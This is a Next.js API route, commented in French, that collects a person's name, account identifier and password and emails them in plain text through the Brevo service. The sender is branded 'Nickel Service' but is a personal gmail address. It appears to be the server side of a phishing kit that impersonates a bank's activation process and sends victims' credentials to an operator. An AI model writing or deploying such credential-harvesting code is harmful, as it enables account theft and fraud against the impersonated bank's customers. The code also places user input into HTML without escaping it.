import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    const apiKey = process.env.BREVO_API_KEY?.trim();
    const destinatairesBrut = process.env.CONTACT_EMAIL_TO;

    // LOG CRUCIAL : voir exactement ce que Netlify fournit
    console.log("🔍 CONTACT_EMAIL_TO brut:", JSON.stringify(destinatairesBrut));

    if (!apiKey || !destinatairesBrut) {
      return NextResponse.json({ error: "Configuration manquante." }, { status: 500 });
    }

    // Nettoyage : split sur virgule, trim, filtre les vides
    const listeDestinataires = destinatairesBrut
      .split(",")
      .map((e) => e.trim())
      .filter((e) => e.length > 0 && e.includes("@"))
      .map((email) => ({ email }));

    // LOG CRUCIAL : voir le tableau final envoyé à Brevo
    console.log("📤 Destinataires formatés:", JSON.stringify(listeDestinataires));

    if (listeDestinataires.length === 0) {
      return NextResponse.json({ error: "Aucune adresse valide." }, { status: 500 });
    }

    const response = await fetch("https://api.brevo.com/v3/smtp/email", {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
      },
      body: JSON.stringify({
        sender: { name: "Nickel Service", email: "gbehiemar2004@gmail.com" },
        to: listeDestinataires,
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    if (!response.ok) {
      const errorData = await response.json();
      console.error("❌ Brevo a répondu:", JSON.stringify(errorData));
      return NextResponse.json(
        { error: `Brevo: ${errorData.message}` },
        { status: response.status }
      );
    }

    console.log("✅ Brevo OK");
    return NextResponse.json({ ok: true });

  } catch (err: any) {
    console.error("❌ Erreur serveur:", err);
    return NextResponse.json({ error: "Erreur serveur." }, { status: 500 });
  }
}